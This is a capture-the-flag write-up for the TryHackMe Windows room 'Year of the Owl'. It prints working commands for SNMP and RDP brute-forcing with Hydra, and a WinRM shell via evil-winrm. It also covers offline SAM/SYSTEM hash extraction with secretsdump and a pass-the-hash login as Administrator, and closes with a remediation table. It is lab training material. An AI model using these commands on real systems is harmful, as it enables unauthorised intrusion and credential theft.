# TryHackMe — Year of the Owl

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Windows
**Skills:** UDP port scanning, SNMP community string brute-forcing, SNMP-based user enumeration, RDP/WinRM credential spraying, Windows Recycle Bin forensics, offline SAM/SYSTEM hash extraction, pass-the-hash

> This writeup redacts credentials and NTLM hash values, keeping the method visible without handing over the room's answers directly.

## Summary

Year of the Owl is an easy-rated Windows room built almost entirely around SNMP, a protocol easy to overlook in a standard TCP-only scan. A weak, guessable community string unlocks a full SNMP data dump, including a complete list of local usernames. One account's password is weak enough to brute-force directly, providing WinRM access. The privilege escalation path, however, requires nothing more exotic than checking the user's Recycle Bin — where someone had previously "deleted" backup copies of the SAM and SYSTEM registry hives, which are then pulled offline and used to recover the Administrator's NTLM hash.

## Enumeration

### Nmap — TCP and UDP

An initial TCP scan returned the usual Windows service set, but didn't immediately reveal anything exploitable. A **UDP** scan was run as a follow-up, since many easily-missed Windows services (like SNMP) run over UDP:

```bash
nmap -sU --top-ports 100 10.10.242.5
```

This revealed **SNMP (UDP/161)** as open — a protocol that, when a weak "community string" (effectively its password) is in use, can leak substantial information about the host.

### SNMP Community String Brute-Forcing

An initial check with a default community string failed:

```bash
snmp-check 10.10.242.5 -c public
```

Brute-forcing against a dedicated SNMP community string wordlist succeeded:

```bash
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings-onesixtyone.txt 10.10.242.5 snmp
```

```
openview
```

### SNMP Enumeration

Re-running `snmp-check` with the valid community string unlocked a full data dump, including the complete list of local user accounts:

```bash
snmp-check 10.10.242.5 -c openview
```

```
Guest
Jareth
Administrator
DefaultAccount
WDAGUtilityAccount
```

(`Jareth` stands out as a non-default account — and as fans of a certain 1986 film will recognize, a thematically appropriate username for this room.)

## Initial Access

### RDP Credential Brute-Forcing

With a confirmed username and RDP available, a direct brute-force attempt was made:

```bash
hydra -l Jareth -P /usr/share/wordlists/rockyou.txt 10.10.242.5 rdp
```

This recovered a very weak, thematically fitting password:

```
Jareth : sarah
```

### Validating and Using the Credentials

```bash
crackmapexec smb 10.10.242.5 -u "Jareth" -p "sarah" --shares
```

Access was confirmed, and a full session was established via WinRM:

```bash
evil-winrm -i 10.10.242.5 -u Jareth -p 'sarah'
```

This provided a shell as **`Jareth`**, and the user flag was retrieved.

## Privilege Escalation

Standard checks (group memberships, privileges, `winpeas.bat`) didn't reveal an obvious escalation path. Manual, deeper enumeration turned to an often-overlooked location: the user's **Recycle Bin**.

### Recycle Bin Forensics

```cmd
cd '$Recycle.bin\S-1-5-21-1987495829-1628902820-919763334-1001'
```

Inside, two files stood out: **`sam.bak`** and **`system.bak`** — backup copies of the **SAM** (Security Account Manager) database and the **SYSTEM** registry hive, which together contain every local account's password hash, encrypted with a key derived from the SYSTEM hive (the "syskey"). Someone had apparently taken a backup of these sensitive files and then deleted them — without realizing the Recycle Bin doesn't actually destroy the data, just marks it for later cleanup.

### Extracting the Hashes

The files were downloaded to the attacker machine using Evil-WinRM's built-in `download` command (or equivalently, by standing up an SMB server and copying them across):

```
download sam.bak
download system.bak
```

With both hives in hand, Impacket's `secretsdump.py` was used to extract every local account's NTLM hash offline:

```bash
secretsdump.py -sam sam.bak -system system.bak LOCAL
```

This recovered the **Administrator**'s NTLM hash.

### Exploitation — Pass-the-Hash

The hash was used directly for authentication, without needing to crack it:

```bash
evil-winrm -i 10.10.242.5 -u Administrator -H '<ntlm-hash>'
```

This provided full administrative access. The final flag was retrieved from the Administrator's desktop, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak SNMP community string | A guessable, non-default-but-still-common community string (`openview`) was in use, exposing extensive host information | Use strong, unique SNMP community strings (or migrate to SNMPv3 with proper authentication/encryption); restrict SNMP access to trusted management hosts only |
| Information disclosure via SNMP | SNMP exposed a full list of local user accounts | Limit what information is exposed via SNMP MIBs where possible; treat SNMP data as sensitive |
| Weak, guessable password | `Jareth`'s RDP/domain password was a common, easily brute-forced word | Enforce strong password policies and account lockout/rate limiting on both RDP and WinRM |
| Sensitive files left in the Recycle Bin | SAM and SYSTEM hive backups were "deleted" but still fully recoverable from the Recycle Bin | Securely wipe (not just delete) any file containing credential material; never leave registry hive backups accessible to any account other than those explicitly authorized for backup/recovery operations |

## Tools Used

- `nmap` — TCP and UDP port scanning
- `snmp-check` — SNMP enumeration
- Hydra — SNMP community string and RDP credential brute-forcing
- CrackMapExec — credential validation over SMB
- `evil-winrm` — WinRM-based remote access and pass-the-hash authentication
- WinPEAS — Windows privilege escalation enumeration
- Impacket (`secretsdump.py`) — offline SAM/SYSTEM hash extraction
